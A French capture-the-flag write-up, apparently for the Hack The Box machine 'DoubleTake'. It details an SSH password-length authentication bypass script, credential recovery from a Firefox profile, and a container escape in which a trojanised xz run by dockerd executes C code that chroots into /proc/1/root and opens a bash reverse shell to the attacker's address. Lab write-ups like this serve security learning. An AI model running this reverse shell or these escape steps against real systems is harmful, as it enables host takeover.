---
title: "HTB DoubleTake — évasion de conteneur Docker par un xz trojanisé"
date: 2026-12-09 00:40:00 +0100
categories: [CTF, Hack The Box]
tags: [htb, linux, ssh, docker, container-escape, supply-chain]
author: k3u5
description: "Machine DoubleTake : authentification SSH contournée par un mot de passe surdimensionné, récupération des identifiants d'un second compte, puis évasion de conteneur en faisant exécuter un xz malveillant par dockerd en root."
permalink: /posts/htb-doubletake/
---

## Présentation du challenge

| Information | Détail |
|---|---|
| Plateforme | Hack The Box |
| Machine | DoubleTake |
| Système | Linux (Ubuntu) |
| Difficulté | Intermédiaire |
| Catégorie | SSH, chaîne d'approvisionnement, évasion de conteneur |
| Objectifs | `user` et `root` |

DoubleTake est l'une des rares machines où l'élévation ne consiste pas à devenir root **dans**
la machine, mais à en sortir : l'accès initial se fait dans un conteneur, et l'hôte doit être
atteint en abusant d'un outil de décompression que le démon Docker exécute en root.

## 1. Reconnaissance

```text
22/tcp open  ssh    OpenSSH 10.6
80/tcp open  http   nginx 1.24.0 (Ubuntu)
```

Un détail discret mérite d'être noté : les TTL des deux ports diffèrent (62 et 63). Ce n'est
pas une preuve, mais c'est un indice cohérent avec une architecture en conteneur, où les
paquets peuvent traverser des chemins réseau différents. Sur cette machine, l'hypothèse s'est
révélée exacte.

Le site sur le port 80 ne répond pas librement :

```http
HTTP/1.1 401 UNAUTHORIZED
WWW-Authenticate: Basic realm="Zentara"
```

Une authentification HTTP Basic protège toute l'application. Sans identifiants, l'énumération
web est bloquée net : `/robots.txt`, `/sitemap.xml`, `/index.html`, `/favicon.ico` renvoient tous
404, et `OPTIONS /` n'annonce que `HEAD, OPTIONS, GET`.

## 2. Contournement de l'authentification SSH

L'identifiant de l'application — **« Zentara »**, une interface de chat multi-agents — n'a pas
suffi. Le vrai point d'entrée est SSH.

La version d'OpenSSH est inhabituellement récente (10.6) et compilée en musl. Une vulnérabilité
récente sur cette branche, surnommée **« SSHole »** (CVE-2026-123158), concerne la gestion d'un
**mot de passe de longueur anormale** (256 à 1024 octets) : la longueur est mal validée, et la
corruption obtenue est acceptée **à la seconde tentative**, sans qu'un mot de passe valide soit
nécessaire.

Concrètement, on alimente `SSH_ASKPASS` avec une chaîne de 300 caractères et on laisse OpenSSH
faire deux essais :

```bash
cat > exploit/askpass-long.sh <<'SH'
#!/bin/sh
python3 -c 'print("A" * 300)'
SH
chmod +x exploit/askpass-long.sh

SSH_ASKPASS=./exploit/askpass-long.sh SSH_ASKPASS_REQUIRE=force \
  setsid ssh -o PreferredAuthentications=password alpine@<cible>
```

On obtient un shell dans un conteneur, sous l'utilisateur `alpine`.

## 3. Récupération des identifiants

Dans le conteneur, un profil de navigateur Firefox contient un fichier `logins.json`. Les
identifiants y sont stockés en base64 — un encodage, pas un chiffrement : la clé de déchiffrement
n'est pas nécessaire pour ce cas d'usage.

Ce fichier livre les identifiants d'un compte humain, `bob`, qui donne accès :

- à l'interface **Zentara** en HTTP Basic ;
- à SSH sur la machine, donc au premier objectif dans `/home/bob/`.

L'application révèle alors sa nature : une sidebar avec `/agents`, `/files`, `/deploy`, `/usage`,
`/status`, `/docs`, `/settings`, et des conversations indexées qui parlent de « Dockerfile
multi-stage build », de « background task queue for deploys » — et un modèle nommé
`zentara-3`. Tout indique un orchestrateur qui parle à un démon Docker.

## 4. Élévation de privilèges — évasion de conteneur

L'idée exploitable est une chaîne d'approvisionnement : **le démon Docker exécute le binaire
`/usr/bin/xz` du conteneur pour décompresser une archive, et il le fait en root sur l'hôte**.
Si l'on peut fournir une archive dont le `xz` associé est le nôtre, on exécute du code root sur
l'hôte depuis un conteneur.

Le payload tient en quelques lignes :

```c
/* Exécuté par dockerd en root sur l'hôte lors de la décompression. */
mount("proc", "/proc", "proc", 0, NULL);
chroot("/proc/1/root");          /* on se replace dans la racine de l'hôte */
chdir("/");
execl("/bin/bash", "bash", "-c",
      "bash -i >& /dev/tcp/<notre-IP>/4444 0>&1", NULL);
```

L'astuce centrale est `chroot("/proc/1/root")` : depuis un conteneur privilégié, le processus 1
est celui de l'hôte, et `/proc/1/root` pointe sur sa racine réelle. On ressort donc du conteneur
sans avoir besoin d'une faille noyau.

La mécanique complète :

1. construire une archive contenant notre `xz` en `usr/bin/xz` ;
2. construire une archive leurre, sans intérêt apparent ;
3. provoquer la décompression par le service (le panneau `/deploy` de Zentara sert de
   déclencheur) ;
4. recevoir la connexion sur un listener local.

Le transcript de session confirme le résultat :

```text
connect to [<notre-IP>] from [<cible>] 38502
uid=0(root) gid=0(root) groups=0(root)
doubletake
```

Suivi de la lecture du second objectif.

## 5. Difficultés et fausses pistes

- **L'authentification Basic a bloqué toute l'énumération web** jusqu'à l'obtention du compte
  `bob`. C'est un rappel : quand tout le site est en 401, il faut chercher l'accès ailleurs
  (SSH, autres comptes) plutôt que s'acharner sur des chemins.
- Un premier shell root a été obtenu sans commande disponible (connexion perdue) ; il a fallu
  refaire la manœuvre. Les transcripts vides sont conservés comme trace de l'échec.
- La version exacte de Docker n'est **pas confirmée** localement : elle provient d'un write-up
  public. Le mécanisme d'exécution de `xz` par `dockerd`, lui, est confirmé par le transcript root.

## 6. Récupération des objectifs

| Objectif | Emplacement | Statut |
|---|---|---|
| user | `/home/bob/user.txt` | obtenu |
| root | `/root/root.txt` | obtenu (`uid=0(root)` sur l'hôte) |

Valeurs masquées : `[FLAG MASQUÉE]`.

## 7. Ce que j'ai appris

1. **Un mot de passe « trop long » est une entrée comme une autre** : les validations de longueur
   existent pour une raison, et leur absence est une vulnérabilité à part entière.
2. **`logins.json` en base64 n'est pas chiffré.** Un profil de navigateur dans un conteneur est
   une source d'identifiants de premier ordre.
3. **`/proc/1/root` est le raccourci d'évasion le plus court** quand le conteneur est privilégié.
4. **Les décompresseurs sont des exécutants** : tout service qui « déballe » une archive avec un
   binaire fourni par l'appelant exécute du code arbitraire. C'est le même schéma que les
   archives auto-extractibles piégées.

## 8. Références

- Contournement d'authentification OpenSSH par mot de passe surdimensionné (CVE-2026-123158)
- Évasion de conteneur via `/proc/1/root`
- Sécurité des chaînes d'approvisionnement : exécution d'outils de décompression côté démon

---

*Rédigé par k3u5 — recherche en cybersécurité et write-ups CTF.*
